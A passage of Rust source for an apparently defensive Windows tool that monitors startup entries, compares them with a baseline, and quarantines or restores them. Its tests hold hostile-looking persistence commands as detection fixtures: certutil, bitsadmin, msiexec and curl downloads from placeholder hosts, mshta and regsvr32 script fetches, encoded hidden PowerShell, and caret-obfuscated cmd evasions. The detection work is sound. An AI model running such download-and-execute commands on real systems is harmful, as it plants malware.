    if let Some(h) = &t.fetch {
        let by_ip = h.parse::<std::net::IpAddr>().is_ok();
        why.push(format!("it fetches from {}{}", h, if by_ip { " (by address, not by name)" } else { "" }));
    }
    why
}

/// New or changed entries versus the baseline.
pub fn diff(baseline: &HashMap<String, String>, now: &[Entry]) -> Vec<Entry> {
    now.iter().filter(|e| baseline.get(&e.key()).map_or(true, |d| *d != e.data)).cloned().collect()
}

// ── Baseline store (data/persistence.json) ─────────────────────────

#[derive(Serialize, Deserialize, Default)]
struct BaselineFile {
    #[serde(default)]
    entries: HashMap<String, String>,
    /// 1 = the snapshot included Administrator-only places (tasks, locked services).
    #[serde(default)]
    view: u8,
    /// `BASELINE_FORMAT` it was saved with (0: before it was recorded).
    #[serde(default)]
    format: u8,
}

/// An entry only the format-2 reader can see (see `BASELINE_FORMAT`).
fn readable_since_format_2(e: &Entry) -> bool {
    let units = |s: &str| s.encode_utf16().count();
    match e.loc {
        Location::Task => e.name.rsplit_once(" #").map_or(false, |(_, n)| !n.is_empty() && n.bytes().all(|b| b.is_ascii_digit())),
        Location::Service => units(e.data.split(" [ServiceDll ").next().unwrap_or("")) >= 2048,
        Location::StartupUser | Location::StartupAll => false,
        _ => e.data == TOO_LONG || units(&e.data) >= 4096,
    }
}

/// The NEW TODAY line for a startup value too long to read: its own reason,
/// never parsed as a program (None for any other entry).
pub fn too_long_note(e: &Entry) -> Option<String> {
    (e.data == TOO_LONG).then(|| format!("{}: a startup value too long to read ({})", e.name, e.loc.label()))
}

pub struct Baseline {
    path:  PathBuf,
    file:  BaselineFile,
    /// A baseline existed on disk (first run = learn silently).
    pub existed: bool,
}

impl Baseline {
    pub fn new(data_dir: &Path) -> Self {
        let path = data_dir.join("persistence.json");
        // `read_store`: missing = fresh start; there but unreadable = moved aside.
        let (file, existed) = match crate::utils::fsx::read_store(&path).ok_or(()) {
            Ok(t) => match serde_json::from_str::<BaselineFile>(&t) {
                Ok(f) => (f, true),
                Err(_) => { crate::utils::fsx::quarantine(&path); (BaselineFile::default(), false) }
            },
            Err(_) => (BaselineFile::default(), false),
        };
        Self { path, file, existed }
    }

    /// Apply a snapshot: returns the entries to judge (new or changed). The
    /// first snapshot, and anything that only became visible because the view
    /// widened (restarted as Administrator), is learned silently.
    pub fn apply(&mut self, now: &[Entry], view: u8) -> Vec<Entry> {
        let fresh = if !self.existed { Vec::new() } else {
            let mut d = diff(&self.file.entries, now);
            if view > self.file.view {
                // Only what an unelevated reader could already see counts as new.
                d.retain(|e| !matches!(e.loc, Location::Task | Location::Service));
            }
            if self.file.format < BASELINE_FORMAT {
                // Only what the older reader could already see counts as new.
                d.retain(|e| !readable_since_format_2(e));
            }
            d
        };
        let mut map: HashMap<String, String> = now.iter().map(|e| (e.key(), e.data.clone())).collect();
        // A narrower view (not elevated) keeps what only the wider one could see.
        if view < self.file.view {
            for (k, v) in &self.file.entries {
                if (k.starts_with("Task|") || k.starts_with("Service|")) && !map.contains_key(k) { map.insert(k.clone(), v.clone()); }
            }
        }
        if map.len() > MAX_BASELINE {
            let mut keys: Vec<String> = map.keys().cloned().collect();
            keys.sort();
            for k in keys.into_iter().skip(MAX_BASELINE) { map.remove(&k); }
        }
        self.file.entries = map;
        // The new format counts as learned only from a run that saw at least
        // as much as before: an unelevated run reads no tasks, so it must not
        // mark their "#2" actions as learned (the next elevated run would
        // then report them all as new).
        if view >= self.file.view { self.file.format = BASELINE_FORMAT; }
        self.file.view = self.file.view.max(view);
        self.existed = true;
        if let Ok(t) = serde_json::to_string(&self.file) { let _ = crate::utils::fsx::write_atomic(&self.path, t); }
        fresh
    }

    pub fn len(&self) -> usize { self.file.entries.len() }
    pub fn is_empty(&self) -> bool { self.file.entries.is_empty() }
}

// ── Reading and watching (Windows) ─────────────────────────────────

/// A full read of every startup place. `view` 1 = scheduled tasks were
/// readable (Administrator).
#[derive(Debug, Clone)]
pub struct Snapshot {
    pub entries: Vec<Entry>,
    pub view:    u8,
}

/// Reads on start and again whenever a watched place changes.
pub struct PersistWatch {
    rx: Option<std::sync::mpsc::Receiver<Snapshot>>,
    pub error: Option<String>,
}

impl PersistWatch {
    pub fn spawn() -> Self {
        #[cfg(windows)]
        {
            let (tx, rx) = std::sync::mpsc::channel();
            let ok = std::thread::Builder::new().name("persist-watch".into()).spawn(move || win::run(tx)).is_ok();
            return if ok { Self { rx: Some(rx), error: None } }
                   else { Self { rx: None, error: Some("couldn't start the startup-entry watch".into()) } };
        }
        #[cfg(not(windows))]
        { Self { rx: None, error: Some("needs Windows".into()) } }
    }

    pub fn drain(&self) -> Option<Snapshot> { self.rx.as_ref()?.try_iter().last() }
}

/// Take an entry out of startup: a Run value is deleted (only if it still
/// holds `r.data`), a Startup-folder file is moved into `quarantine_dir`.
/// Returns where a file went (for the undo).
pub fn remove_entry(r: &Entry, quarantine_dir: &Path) -> Result<Option<String>, String> {
    if let Some((machine, path)) = r.loc.reg_path() {
        #[cfg(windows)]
        { return win::delete_value(machine, path, &r.name, &r.data).map(|_| None); }
        #[cfg(not(windows))]
        { let _ = (machine, path); return Err("needs Windows".into()); }
    }
    match (r.loc, &r.file) {
        (Location::StartupUser | Location::StartupAll, Some(f)) => {
            fs::create_dir_all(quarantine_dir).map_err(|e| e.to_string())?;
            let stamp = std::time::SystemTime::now().duration_since(std::time::UNIX_EPOCH).map(|d| d.as_secs()).unwrap_or(0);
            let file = Path::new(f).file_name().map(|n| n.to_string_lossy().to_string()).unwrap_or_else(|| "entry".into());
            let dest = quarantine_dir.join(format!("{}_{}", stamp, file));
            move_file(Path::new(f), &dest)?;
            Ok(Some(dest.to_string_lossy().to_string()))
        }
        _ => Err("this kind of entry can't be removed from here".into()),
    }
}

/// Put a removed entry back exactly as it was.
pub fn restore_entry(r: &Entry, moved_to: Option<&str>) -> Result<(), String> {
    if let Some((machine, path)) = r.loc.reg_path() {
        #[cfg(windows)]
        { return win::set_value(machine, path, &r.name, &r.data, if r.reg_type == 2 { 2 } else { 1 }); }
        #[cfg(not(windows))]
        { let _ = (machine, path); return Err("needs Windows".into()); }
    }
    match (r.file.as_deref(), moved_to) {
        (Some(orig), Some(q)) => {
            if Path::new(orig).exists() { return Err("a file with that name is already back in the Startup folder".into()); }
            move_file(Path::new(q), Path::new(orig))
        }
        _ => Err("nothing to restore".into()),
    }
}

fn move_file(from: &Path, to: &Path) -> Result<(), String> {
    if fs::rename(from, to).is_ok() { return Ok(()); }
    fs::copy(from, to).map_err(|e| e.to_string())?;
    fs::remove_file(from).map_err(|e| format!("copied but couldn't remove the original: {}", e))
}

#[cfg(windows)]
mod win {
    use super::*;
    use std::sync::mpsc::Sender;

    type Handle = isize;
    const HKCU: isize = 0x8000_0001u32 as i32 as isize;
    const HKLM: isize = 0x8000_0002u32 as i32 as isize;
    const KEY_READ: u32 = 0x20019;
    const KEY_SET_VALUE: u32 = 0x0002;
    const KEY_QUERY_VALUE: u32 = 0x0001;
    const REG_NOTIFY_CHANGE_NAME: u32 = 0x1;
    const REG_NOTIFY_CHANGE_LAST_SET: u32 = 0x4;
    const RRF_RT_REG_SZ_EXPAND: u32 = 0x2 | 0x4;
    const RRF_RT_DWORD: u32 = 0x18;
    const RRF_NOEXPAND: u32 = 0x1000_0000;
    const FILE_NOTIFY_CHANGE_FILE_NAME: u32 = 0x1;
    const FILE_NOTIFY_CHANGE_LAST_WRITE: u32 = 0x10;
    const INVALID: Handle = -1;
    const INFINITE: u32 = 0xFFFF_FFFF;
    const WAIT_TIMEOUT: u32 = 0x102;
    const SERVICES: &str = r"SYSTEM\CurrentControlSet\Services";

    #[link(name = "advapi32")]
    extern "system" {
        fn RegOpenKeyExW(hkey: isize, sub: *const u16, opts: u32, sam: u32, out: *mut isize) -> i32;
        fn RegEnumValueW(hkey: isize, i: u32, name: *mut u16, name_len: *mut u32, r: *mut u32, ty: *mut u32, data: *mut u8, cb: *mut u32) -> i32;
        fn RegEnumKeyExW(hkey: isize, i: u32, name: *mut u16, len: *mut u32, r: *mut u32, class: *mut u16, cl: *mut u32, ft: *mut u64) -> i32;
        fn RegGetValueW(hkey: isize, sub: *const u16, value: *const u16, flags: u32, ty: *mut u32, data: *mut u8, cb: *mut u32) -> i32;
        fn RegNotifyChangeKeyValue(hkey: isize, subtree: i32, filter: u32, event: Handle, asynchronous: i32) -> i32;
        fn RegDeleteValueW(hkey: isize, name: *const u16) -> i32;
        fn RegSetValueExW(hkey: isize, name: *const u16, r: u32, ty: u32, data: *const u8, cb: u32) -> i32;
        fn RegCloseKey(hkey: isize) -> i32;
    }
    #[link(name = "kernel32")]
    extern "system" {
        fn CreateEventW(attrs: *const u8, manual_reset: i32, initial: i32, name: *const u16) -> Handle;
        fn WaitForMultipleObjects(n: u32, handles: *const Handle, wait_all: i32, ms: u32) -> u32;
        fn FindFirstChangeNotificationW(path: *const u16, subtree: i32, filter: u32) -> Handle;
        fn FindNextChangeNotification(h: Handle) -> i32;
    }

    fn wide(s: &str) -> Vec<u16> { s.encode_utf16().chain(std::iter::once(0)).collect() }

    fn open(root: isize, path: &str, sam: u32) -> Option<isize> {
        let mut k = 0isize;
        (unsafe { RegOpenKeyExW(root, wide(path).as_ptr(), 0, sam, &mut k) } == 0).then_some(k)
    }

    const ERROR_MORE_DATA: i32 = 234;
    /// A registry string that comfortably holds a Cobalt-Strike service command.
    const MAX_REG_STRING_BYTES: usize = 1024 * 1024;

    fn string_value(k: isize, sub: &str, value: &str) -> Option<String> {
        let mut buf = vec![0u16; 2048];
        // A long ImagePath (a 3–4 KB encoded command) overflows the first buffer:
        // Windows reports the size it needs, so grow and read it rather than drop it.
        loop {
            let mut cb = (buf.len() * 2) as u32;
            let r = unsafe { RegGetValueW(k, wide(sub).as_ptr(), wide(value).as_ptr(), RRF_RT_REG_SZ_EXPAND | RRF_NOEXPAND,
                                          std::ptr::null_mut(), buf.as_mut_ptr() as *mut u8, &mut cb) };
            if r == ERROR_MORE_DATA && (cb as usize) > buf.len() * 2 && (cb as usize) <= MAX_REG_STRING_BYTES {
                buf = vec![0u16; (cb as usize / 2) + 1];
                continue;
            }
            if r != 0 { return None; }
            let n = (cb as usize / 2).min(buf.len());
            let s = &buf[..n];
            let end = s.iter().position(|&u| u == 0).unwrap_or(n);
            return Some(String::from_utf16_lossy(&s[..end]));
        }
    }

    fn dword(k: isize, sub: &str, value: &str) -> Option<u32> {
        let mut v = 0u32;
        let mut cb = 4u32;
        (unsafe { RegGetValueW(k, wide(sub).as_ptr(), wide(value).as_ptr(), RRF_RT_DWORD, std::ptr::null_mut(),
                               &mut v as *mut u32 as *mut u8, &mut cb) } == 0).then_some(v)
    }

    /// (name, data, type) of every string value under a key.
    fn values(k: isize) -> Vec<(String, String, u32)> {
        let mut out = Vec::new();
        for i in 0..1024u32 {
            let mut name = [0u16; 512];
            let mut nlen = name.len() as u32;
            let mut data = vec![0u8; 8192];
            let mut cb = data.len() as u32;
            let mut ty = 0u32;
            let mut r = unsafe { RegEnumValueW(k, i, name.as_mut_ptr(), &mut nlen, std::ptr::null_mut(), &mut ty, data.as_mut_ptr(), &mut cb) };
            // A value over 8 KB (a Cobalt-Strike-style encoded command) overflows
            // the buffer: Windows reports the size, so grow and re-read it.
            if r == ERROR_MORE_DATA && (cb as usize) > data.len() && (cb as usize) <= MAX_REG_STRING_BYTES {
                data = vec![0u8; cb as usize];
                nlen = name.len() as u32;
                r = unsafe { RegEnumValueW(k, i, name.as_mut_ptr(), &mut nlen, std::ptr::null_mut(), &mut ty, data.as_mut_ptr(), &mut cb) };
            }
            if r == 259 { break; } // ERROR_NO_MORE_ITEMS
            if r == ERROR_MORE_DATA {
                // Still too big to read: don't drop it silently — name it, flagged.
                out.push((String::from_utf16_lossy(&name[..(nlen as usize).min(name.len())]),
                          TOO_LONG.to_string(), 1));
                continue;
            }
            if r != 0 { continue; } // other error: skip that one
            if ty != 1 && ty != 2 { continue; }
            let units: Vec<u16> = data[..cb as usize].chunks_exact(2).map(|c| u16::from_le_bytes([c[0], c[1]])).take_while(|&u| u != 0).collect();
            out.push((String::from_utf16_lossy(&name[..nlen as usize]), String::from_utf16_lossy(&units), ty));
        }
        out
    }

    fn subkeys(k: isize) -> Vec<String> {
        let mut out = Vec::new();
        for i in 0..8192u32 {
            let mut buf = [0u16; 512];
            let mut len = buf.len() as u32;
            let r = unsafe { RegEnumKeyExW(k, i, buf.as_mut_ptr(), &mut len, std::ptr::null_mut(), std::ptr::null_mut(), std::ptr::null_mut(), std::ptr::null_mut()) };
            if r != 0 { break; }
            out.push(String::from_utf16_lossy(&buf[..len as usize]));
        }
        out
    }

    const RUNS: [Location; 6] = [Location::RunUser, Location::RunOnceUser, Location::RunMachine,
                                 Location::RunOnceMachine, Location::RunMachine32, Location::RunOnceMachine32];

    fn startup_dirs() -> Vec<(Location, PathBuf)> {
        let mut v = Vec::new();
        if let Ok(a) = std::env::var("APPDATA") { v.push((Location::StartupUser, PathBuf::from(a).join(r"Microsoft\Windows\Start Menu\Programs\Startup"))); }
        if let Ok(p) = std::env::var("ProgramData") { v.push((Location::StartupAll, PathBuf::from(p).join(r"Microsoft\Windows\Start Menu\Programs\StartUp"))); }
        v
    }

    fn tasks_dir() -> PathBuf {
        PathBuf::from(std::env::var("SystemRoot").unwrap_or_else(|_| r"C:\Windows".into())).join(r"System32\Tasks")
    }

    fn read_tasks(dir: &Path, root: &Path, out: &mut Vec<Entry>, budget: &mut usize) {
        let Ok(rd) = fs::read_dir(dir) else { return };
        for e in rd.flatten() {
            if *budget == 0 { return; }
            let p = e.path();
            if p.is_dir() { read_tasks(&p, root, out, budget); continue; }
            *budget -= 1;
            let Ok(bytes) = fs::read(&p) else { continue };
            if bytes.len() > 512 * 1024 { continue; }
            let text = if bytes.starts_with(&[0xFF, 0xFE]) {
                String::from_utf16_lossy(&bytes[2..].chunks_exact(2).map(|c| u16::from_le_bytes([c[0], c[1]])).collect::<Vec<_>>())
            } else { String::from_utf8_lossy(&bytes).to_string() };
            let base = p.strip_prefix(root).map(|r| format!("\\{}", r.to_string_lossy())).unwrap_or_else(|_| p.to_string_lossy().to_string());
            for (idx, cmd) in task_commands(&text).into_iter().enumerate() {
                // Keep each action's own key (a task can run more than one).
                let name = if idx == 0 { base.clone() } else { format!("{} #{}", base, idx + 1) };
                out.push(Entry { loc: Location::Task, name, data: cmd, reg_type: 0, file: None, dll: None });
            }
        }
    }

    pub(super) fn read_all() -> Snapshot {
        let mut out = Vec::new();
        for loc in RUNS {
            let (machine, path) = loc.reg_path().expect("run location");
            let Some(k) = open(if machine { HKLM } else { HKCU }, path, KEY_READ) else { continue };
            for (name, data, ty) in values(k) {
                out.push(Entry { loc, name, data, reg_type: ty, file: None, dll: None });
            }
            unsafe { RegCloseKey(k) };
        }
        if let Some(k) = open(HKLM, SERVICES, KEY_READ) {
            for svc in subkeys(k) {
                let ty = dword(k, &svc, "Type").unwrap_or(0);
                // Win32 services only (own / shared process, per-user); drivers can't phone home.
                if ty & 0x30 == 0 { continue; }
                let Some(image) = string_value(k, &svc, "ImagePath") else { continue };
                let dll = if image.to_ascii_lowercase().contains("svchost") {
                    string_value(k, &format!(r"{}\Parameters", svc), "ServiceDll")
                } else { None };
                let data = match &dll { Some(d) => format!("{} [ServiceDll {}]", image, d), None => image };
                out.push(Entry { loc: Location::Service, name: svc, data, reg_type: 0, file: None, dll });
            }
            unsafe { RegCloseKey(k) };
        }
        for (loc, dir) in startup_dirs() {
            let Ok(rd) = fs::read_dir(&dir) else { continue };
            for e in rd.flatten() {
                let p = e.path();
                if !p.is_file() { continue; }
                let name = e.file_name().to_string_lossy().to_string();
                if name.eq_ignore_ascii_case("desktop.ini") { continue; }
                let data = if name.to_ascii_lowercase().ends_with(".lnk") {
                    match fs::read(&p).ok().filter(|b| b.len() <= 64 * 1024).and_then(|b| lnk_target(&b)) {
                        Some((t, a)) if a.is_empty() => format!("\"{}\"", t),
                        Some((t, a)) => format!("\"{}\" {}", t, a),
                        None => String::new(), // no LinkInfo: judged as unknown, not guessed
                    }
                } else { format!("\"{}\"", p.display()) };
                out.push(Entry { loc, name, data, reg_type: 0, file: Some(p.to_string_lossy().to_string()), dll: None });
            }
        }
        let tasks = tasks_dir();
        let view = if fs::read_dir(&tasks).is_ok() {
            let mut budget = 4000usize;
            read_tasks(&tasks, &tasks, &mut out, &mut budget);
            1
        } else { 0 };
        Snapshot { entries: out, view }
    }

    pub(super) fn run(tx: Sender<Snapshot>) {
        // Change sources: the Run keys, the Services key, the Startup folders
        // and (when readable) the Tasks folder. Each is re-armed after firing.
        let mut regs: Vec<(isize, Handle, bool)> = Vec::new(); // key, event, subtree
        for loc in RUNS {
            let (machine, path) = loc.reg_path().expect("run location");
            if let Some(k) = open(if machine { HKLM } else { HKCU }, path, KEY_READ) {
                let ev = unsafe { CreateEventW(std::ptr::null(), 0, 0, std::ptr::null()) };
                if ev != 0 { regs.push((k, ev, false)); }
            }
        }
        if let Some(k) = open(HKLM, SERVICES, KEY_READ) {
            let ev = unsafe { CreateEventW(std::ptr::null(), 0, 0, std::ptr::null()) };
            if ev != 0 { regs.push((k, ev, true)); }
        }
        let arm = |k: isize, ev: Handle, subtree: bool| unsafe {
            RegNotifyChangeKeyValue(k, subtree as i32, REG_NOTIFY_CHANGE_NAME | REG_NOTIFY_CHANGE_LAST_SET, ev, 1);
        };
        for &(k, ev, sub) in &regs { arm(k, ev, sub); }
        let mut dirs: Vec<Handle> = Vec::new();
        let mut dir_paths: Vec<(PathBuf, bool)> = startup_dirs().into_iter().map(|(_, p)| (p, false)).collect();
        dir_paths.push((tasks_dir(), true));
        for (p, sub) in &dir_paths {
            let h = unsafe { FindFirstChangeNotificationW(wide(&p.to_string_lossy()).as_ptr(), *sub as i32,
                                                          FILE_NOTIFY_CHANGE_FILE_NAME | FILE_NOTIFY_CHANGE_LAST_WRITE) };
            if h != INVALID && h != 0 { dirs.push(h); }
        }
        let handles: Vec<Handle> = regs.iter().map(|r| r.1).chain(dirs.iter().copied()).collect();
        if tx.send(read_all()).is_err() { return; }
        loop {
            let w = unsafe { WaitForMultipleObjects(handles.len() as u32, handles.as_ptr(), 0, INFINITE) } as usize;
            if w >= handles.len() { std::thread::sleep(std::time::Duration::from_secs(5)); continue; }
            // Debounce: installers write in bursts, and services write often.
            let mut fired = vec![w];
            std::thread::sleep(std::time::Duration::from_millis(1500));
            loop {
                let w2 = unsafe { WaitForMultipleObjects(handles.len() as u32, handles.as_ptr(), 0, 0) };
                if w2 == WAIT_TIMEOUT || (w2 as usize) >= handles.len() { break; }
                fired.push(w2 as usize);
                if fired.len() > 64 { break; }
            }
            for i in fired {
                if i < regs.len() { let (k, ev, sub) = regs[i]; arm(k, ev, sub); }
                else if let Some(&h) = dirs.get(i - regs.len()) { unsafe { FindNextChangeNotification(h) }; }
            }
            if tx.send(read_all()).is_err() { return; }
            crate::utils::wake::wake();
            // At most one full read every 5 s.
            std::thread::sleep(std::time::Duration::from_secs(5));
        }
    }

    pub(super) fn delete_value(machine: bool, path: &str, name: &str, expect: &str) -> Result<(), String> {
        let root = if machine { HKLM } else { HKCU };
        let k = open(root, path, KEY_SET_VALUE | KEY_QUERY_VALUE)
            .ok_or_else(|| if machine { "Windows refused (needs Administrator)".to_string() } else { "the key couldn't be opened".to_string() })?;
        let current = string_value(k, "", name);
        let r = if current.as_deref() != Some(expect) {
            Err("the entry changed since it was seen \u{2014} not removed".to_string())
        } else {
            match unsafe { RegDeleteValueW(k, wide(name).as_ptr()) } { 0 => Ok(()), 5 => Err("Windows refused (needs Administrator)".into()), e => Err(format!("error {}", e)) }
        };
        unsafe { RegCloseKey(k) };
        r
    }

    pub(super) fn set_value(machine: bool, path: &str, name: &str, data: &str, ty: u32) -> Result<(), String> {
        let root = if machine { HKLM } else { HKCU };
        let k = open(root, path, KEY_SET_VALUE)
            .ok_or_else(|| if machine { "Windows refused (needs Administrator)".to_string() } else { "the key couldn't be opened".to_string() })?;
        let w = wide(data);
        let r = unsafe { RegSetValueExW(k, wide(name).as_ptr(), 0, ty, w.as_ptr() as *const u8, (w.len() * 2) as u32) };
        unsafe { RegCloseKey(k) };
        match r { 0 => Ok(()), 5 => Err("Windows refused (needs Administrator)".into()), e => Err(format!("error {}", e)) }
    }

    #[cfg(test)]
    pub(super) fn test_key_roundtrip() {
        // A throwaway key under HKCU, removed at the end.
        let path = format!(r"Software\ThoughtSlayerTest_{}", std::process::id());
        #[link(name = "advapi32")]
        extern "system" {
            fn RegCreateKeyExW(h: isize, sub: *const u16, r: u32, class: *const u16, opts: u32, sam: u32, sa: *const u8, out: *mut isize, disp: *mut u32) -> i32;
            fn RegDeleteTreeW(h: isize, sub: *const u16) -> i32;
        }
        let mut k = 0isize;
        let mut disp = 0u32;
        assert_eq!(unsafe { RegCreateKeyExW(HKCU, wide(&path).as_ptr(), 0, std::ptr::null(), 0, 0xF003F, std::ptr::null(), &mut k, &mut disp) }, 0);
        unsafe { RegCloseKey(k) };
        set_value(false, &path, "Probe", r"%APPDATA%\x.exe", 2).unwrap();
        let k = open(HKCU, &path, KEY_READ).unwrap();
        let v = values(k);
        unsafe { RegCloseKey(k) };
        assert_eq!(v, vec![("Probe".to_string(), r"%APPDATA%\x.exe".to_string(), 2)], "stored unexpanded, with its type");
        assert!(delete_value(false, &path, "Probe", "something else").is_err(), "a changed value is left alone");
        delete_value(false, &path, "Probe", r"%APPDATA%\x.exe").unwrap();
        let k = open(HKCU, &path, KEY_READ).unwrap();
        assert!(values(k).is_empty());
        unsafe { RegCloseKey(k) };
        // Remove the throwaway key itself (RegDeleteTreeW clears it; the key goes with its parent's delete).
        #[link(name = "advapi32")]
        extern "system" { fn RegDeleteKeyW(h: isize, sub: *const u16) -> i32; }
        unsafe { RegDeleteTreeW(HKCU, wide(&path).as_ptr()) };
        unsafe { RegDeleteKeyW(HKCU, wide(&path).as_ptr()) };
        assert!(open(HKCU, &path, KEY_READ).is_none(), "the test key is gone");
    }
}

// ── Tests ──────────────────────────────────────────────────────────

#[cfg(test)]
mod tests {
    use super::*;

    fn env(n: &str) -> Option<String> {
        match n.to_ascii_uppercase().as_str() {
            "APPDATA" => Some(r"C:\Users\a\AppData\Roaming".into()),
            "SYSTEMROOT" | "WINDIR" => Some(r"C:\Windows".into()),
            "LOCALAPPDATA" => Some(r"C:\Users\a\AppData\Local".into()),
            _ => None,
        }
    }
    fn p(cmd: &str) -> Target { parse_command(cmd, r"C:\Windows", env) }

    #[test]
    fn command_lines_resolve_to_the_program_started() {
        assert_eq!(p(r#""C:\Program Files\LGHUB\system_tray\lghub_system_tray.exe" --minimized"#).exe,
                   r"C:\Program Files\LGHUB\system_tray\lghub_system_tray.exe");
        // Unquoted with spaces (the classic unquoted path).
        assert_eq!(p(r"C:\Program Files\Docker\Docker\Docker Desktop.exe").exe, r"C:\Program Files\Docker\Docker\Docker Desktop.exe");
        assert_eq!(p(r"C:\Program Files\Vendor App\svc.exe -k run").exe, r"C:\Program Files\Vendor App\svc.exe");
        assert_eq!(p(r"%APPDATA%\x\y.exe /silent").exe, r"C:\Users\a\AppData\Roaming\x\y.exe");
        assert_eq!(p(r"%UNKNOWNVAR%\y.exe").exe, r"%UNKNOWNVAR%\y.exe", "unknown variables stay");
        assert_eq!(p(r"\??\C:\Tools\agent.exe").exe, r"C:\Tools\agent.exe");
        assert_eq!(p(r"\SystemRoot\System32\svchost.exe -k netsvcs").exe, r"C:\Windows\System32\svchost.exe");
        assert_eq!(p(r"system32\DRIVERS\foo.sys").exe, r"C:\Windows\system32\DRIVERS\foo.sys");
        assert_eq!(p("rundll32.exe x.dll,Run").exe, r"C:\Windows\System32\rundll32.exe");
        assert_eq!(p("powershell -nop").exe, r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe");
        assert_eq!(p("cmd /c x").exe, r"C:\Windows\System32\cmd.exe");
        assert_eq!(p("").exe, "");
    }

    #[test]
    fn script_hosts_reveal_what_they_run() {
        assert_eq!(p(r#"rundll32.exe "C:\Users\a\AppData\Local\Temp\x.dll",DllRegisterServer"#).payload.as_deref(),
                   Some(r"C:\Users\a\AppData\Local\Temp\x.dll"));
        assert_eq!(p(r#"wscript.exe //B "%APPDATA%\svc\run.vbs""#).payload.as_deref(), Some(r"C:\Users\a\AppData\Roaming\svc\run.vbs"));
        assert_eq!(p("powershell.exe -NoP -W Hidden -Enc SQBFAFgA").note, Some("an encoded PowerShell command"));
        assert_eq!(p("powershell -w hidden -c iex(1)").note, Some("a hidden PowerShell window"));
        assert_eq!(p(r#"powershell.exe -ExecutionPolicy Bypass -File "C:\Users\a\AppData\Roaming\u.ps1""#).payload.as_deref(),
                   Some(r"C:\Users\a\AppData\Roaming\u.ps1"));
        assert_eq!(p("mshta.exe https://example.test/a.hta").note, Some("a web page or inline script run as a program (mshta)"));
        assert_eq!(p("regsvr32 /s /n /u /i:https://example.test/f.sct scrobj.dll").note, Some("a script fetched from the internet (regsvr32)"));
        let c = p(r#"cmd.exe /c start "" "C:\Users\a\Downloads\drop.exe""#);
        assert_eq!(c.payload.as_deref(), Some(r"C:\Users\a\Downloads\drop.exe"), "start's title is skipped");
        assert_eq!(p(r#""C:\Program Files\App\app.exe""#).payload, None, "ordinary programs have no payload");
    }

    #[test]
    fn windows_download_tools_reveal_what_they_fetch() {
        let c = p(r"certutil.exe -urlcache -split -f http://203.0.113.7/a.exe %LOCALAPPDATA%\Temp\a.exe");
        assert_eq!(c.note, Some("a file downloaded at every logon (certutil)"));
        assert_eq!(c.payload.as_deref(), Some(r"C:\Users\a\AppData\Local\Temp\a.exe"));
        assert_eq!(c.fetch.as_deref(), Some("203.0.113.7"));
        let why = interesting(&c, &facts(Some(true), PathClass::System), None);
        assert!(why.iter().any(|w| w.contains("certutil")) && why.iter().any(|w| w.contains("by address")), "{why:?}");
        assert_eq!(p(r"certutil -decode C:\Users\a\x.txt C:\Users\a\x.exe").payload.as_deref(), Some(r"C:\Users\a\x.exe"));
        let b = p(r#"bitsadmin /transfer upd /download /priority high https://cdn.example.test/u.exe "C:\Users\a\AppData\Roaming\u.exe""#);
        assert_eq!(b.note, Some("a file downloaded at every logon (bitsadmin)"));
        assert_eq!(b.payload.as_deref(), Some(r"C:\Users\a\AppData\Roaming\u.exe"));
        assert_eq!(b.fetch.as_deref(), Some("cdn.example.test"));
        let n = p(r#"bitsadmin /SetNotifyCmdLine upd "C:\Users\a\AppData\Roaming\u.exe" NULL"#);
        assert_eq!(n.note, Some("a command run when a download finishes (bitsadmin)"));
        assert_eq!(n.payload.as_deref(), Some(r"C:\Users\a\AppData\Roaming\u.exe"));
        assert_eq!(p("msiexec /q /i http://198.51.100.2/p.msi").note, Some("an installer fetched from the internet (msiexec)"));
        assert_eq!(p(r#"msiexec /i "C:\Users\a\Downloads\p.msi""#).payload.as_deref(), Some(r"C:\Users\a\Downloads\p.msi"));
        let cu = p(r"curl.exe -s -o C:\Users\a\AppData\Local\x.exe https://example.test/x.exe");
        assert_eq!(cu.payload.as_deref(), Some(r"C:\Users\a\AppData\Local\x.exe"));
        // Wrapped: the inner program's story is kept.
        let w = p(r#"cmd /c certutil -urlcache -f http://203.0.113.7/a.exe C:\Users\a\a.exe"#);
        assert_eq!(w.note, Some("a file downloaded at every logon (certutil)"));
        assert_eq!(w.fetch.as_deref(), Some("203.0.113.7"));
        let f = p(r#"forfiles /p C:\Windows\System32 /m notepad.exe /c "C:\Users\a\AppData\Roaming\x.exe""#);
        assert_eq!(f.payload.as_deref(), Some(r"C:\Users\a\AppData\Roaming\x.exe"));
        let h = p(r#"conhost.exe --headless powershell -enc SQBFAFgA"#);
        assert_eq!(h.note, Some("an encoded PowerShell command"));
        assert!(h.payload.as_deref().map_or(false, |x| x.ends_with("powershell.exe")), "{h:?}");
        assert_eq!(p(r#"pcalua.exe -a C:\Users\a\Downloads\x.exe"#).payload.as_deref(), Some(r"C:\Users\a\Downloads\x.exe"));
        assert_eq!(p(r#"wmic process call create "C:\Users\a\x.exe""#).payload.as_deref(), Some(r"C:\Users\a\x.exe"));
        assert_eq!(p(r#"wmic os get /format:"https://example.test/x.xsl""#).note, Some("a stylesheet script fetched from the internet (wmic)"));
        assert_eq!(p(r#"C:\Windows\Microsoft.NET\Framework64\v4.0.30319\MSBuild.exe C:\Users\a\p.xml"#).payload.as_deref(), Some(r"C:\Users\a\p.xml"));
        assert_eq!(p(r#"odbcconf /a {regsvr C:\Users\a\x.dll}"#).payload.as_deref(), Some(r"C:\Users\a\x.dll"));
        // Ordinary signed programs with ordinary arguments stay quiet.
        assert!(interesting(&p(r#""C:\Program Files\App\app.exe" --url https://example.test"#), &facts(Some(true), PathClass::ProgramFiles), None).is_empty(),
            "a URL argument to an ordinary program is its own business");
        assert_eq!(url_host(r"\\evil.test\share\x.exe").as_deref(), Some("evil.test"));
        assert_eq!(url_host("http://user@[2001:db8::1]:8080/x").as_deref(), Some("2001:db8::1"));
    }

    #[test]
    fn audit_evasions_are_parsed() {
        // The whole command quoted, cmd /r, carets.
        for cmd in [r#"cmd /c "certutil -urlcache -f http://203.0.113.7/a.exe C:\Users\a\a.exe""#,
                    r#"cmd.exe /r certutil -urlcache -f http://203.0.113.7/a.exe C:\Users\a\a.exe"#,
                    r#"cmd /c c^ertutil -urlcache -f http://203.0.113.7/a.exe C:\Users\a\a.exe"#] {
            let t = p(cmd);
            assert_eq!(t.note, Some("a file downloaded at every logon (certutil)"), "{cmd}");
            assert_eq!(t.fetch.as_deref(), Some("203.0.113.7"), "{cmd}");
            assert!(t.runner.as_deref().map_or(false, |r| r.ends_with("certutil.exe")), "{cmd}: {t:?}");
        }
        // A full path with no extension, and an .exe inside the URL.
